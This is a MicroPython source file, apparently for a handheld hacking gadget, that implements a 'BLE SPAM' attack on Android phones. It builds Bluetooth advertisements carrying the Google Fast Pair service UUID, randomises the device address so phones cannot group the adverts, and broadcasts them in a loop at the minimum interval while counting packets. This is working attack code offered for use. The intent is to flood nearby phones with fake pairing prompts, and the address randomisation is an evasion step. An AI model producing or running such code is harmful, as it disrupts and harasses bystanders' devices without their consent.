import ubluetooth
import struct
import time

import settings
from oled import ui


def _montar_advertising_android():
    # Service Data com Fast Pair UUID (0xFE2C)
    # Nota: Model ID generico - popup completo requer registro oficial no Google
    model_id = bytes([0x00, 0x00, 0x00])  # 24 bits genericos

    payload = struct.pack("<H", 0xFE2C)  # UUID little-endian
    payload += model_id

    return struct.pack("BB", len(payload) + 1, 0x16) + payload  # 0x16 = Service Data


def executar_ble_spam_android(oled, botao_select):
    ble = ubluetooth.BLE()
    ble.active(True)

    try:
        # NRPA: endereco aleatorio nao resolvivel, evita que o
        # telefone trate os anuncios como vindos do mesmo dispositivo
        ble.config(addr_mode=0x03)
    except Exception:
        pass

    # Aguarda botao ser solto antes de comecar
    botao_select.aguardar_solto()

    contador = 0
    adv_data = _montar_advertising_android()
    intervalo = settings.obter("intervalo_ble_spam")

    while True:
        if botao_select.segurando():
            botao_select.aguardar_solto()
            break

        try:
            # intervalo minimo do BLE e 20000us (20ms)
            ble.gap_advertise(20000, adv_data)
        except Exception:
            pass

        contador += 1

        ui.desenhar_status(oled, "BLE SPAM", [
            ("Android Mode", 18, 20),
            ("Pacotes:", 10, 36),
            (str(contador), 90, 36),
        ])

        time.sleep(intervalo)

    ble.gap_advertise(None)
    ble.active(False)
